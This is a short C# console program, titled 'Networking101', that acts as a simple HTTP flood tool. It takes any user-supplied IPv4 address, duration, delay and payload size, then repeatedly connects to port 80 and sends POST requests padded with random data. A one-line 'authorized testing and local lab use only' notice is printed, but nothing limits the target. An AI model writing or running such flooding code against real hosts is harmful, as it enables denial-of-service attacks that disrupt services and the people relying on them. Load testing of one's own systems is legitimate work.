using System;
using System.Diagnostics;
using System.IO;
using System.Net;
using System.Net.Sockets;
using System.Security.Cryptography;
using System.Text;
using System.Threading;

class Networking101
{
    static void Connect()
    {
        Console.WriteLine("packet duraton seconds");
        int dur = int.Parse(Console.ReadLine());
        Console.WriteLine("Packet delay milleseconds");
        int del = int.Parse(Console.ReadLine());

        Console.WriteLine("Type a valid ipv4");
        string? server = Console.ReadLine();

        if (!IPAddress.TryParse(server, out IPAddress? targetIp))
        {
            Console.WriteLine("Invalid IP address!");
            return;
        }
        Console.WriteLine($"Valid IP address: {targetIp}");

        Console.WriteLine("Type a valid packet size in kb");
        if (!int.TryParse(Console.ReadLine(), out int sizeKb) || sizeKb < 0)
        {
            Console.WriteLine("Invalid size!");
            return;
        }

        // 1. Generate and encode the body into bytes FIRST
        const string chars = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789";
        string randomBody = RandomNumberGenerator.GetString(chars, sizeKb * 1024);
        byte[] bodyBytes = Encoding.UTF8.GetBytes(randomBody);

        // 2. Build headers using bodyBytes.Length for Content-Length
        string randomPath = $"/data-{Random.Shared.Next(1, 1000)}";
        string headers =
            $"POST {randomPath} HTTP/1.1\r\n" +
            $"Host: {targetIp}\r\n" +
            $"Content-Type: text/plain; charset=utf-8\r\n" +
            $"Content-Length: {bodyBytes.Length}\r\n" +
            $"Connection: close\r\n\r\n";

        byte[] headerBytes = Encoding.ASCII.GetBytes(headers);

        int port = 80;
        Stopwatch timer = Stopwatch.StartNew();

        while (dur > timer.Elapsed.TotalSeconds)
        {
            using TcpClient client = new TcpClient();

            try
            {
                client.Connect(targetIp, port);

                if (client.Connected)
                {
                    Console.WriteLine("Connected!");
                    using NetworkStream stream = client.GetStream();

                    // 3. Write headers and body bytes to the stream
                    stream.Write(headerBytes, 0, headerBytes.Length);
                    stream.Write(bodyBytes, 0, bodyBytes.Length);

                    int totalSent = headerBytes.Length + bodyBytes.Length;
                    Console.WriteLine($"Sent {totalSent} bytes ({bodyBytes.Length} body bytes)!");
                }
            }
            catch (Exception ex) when (ex is SocketException || ex is IOException)
            {
                Console.WriteLine($"Connection failed: {ex.Message}");
            }

            Thread.Sleep(del);
        }

        timer.Stop();
    }

    static void Main()
    {
        Console.WriteLine("For authorized testing and local lab use only.");
        Connect();
    }
}
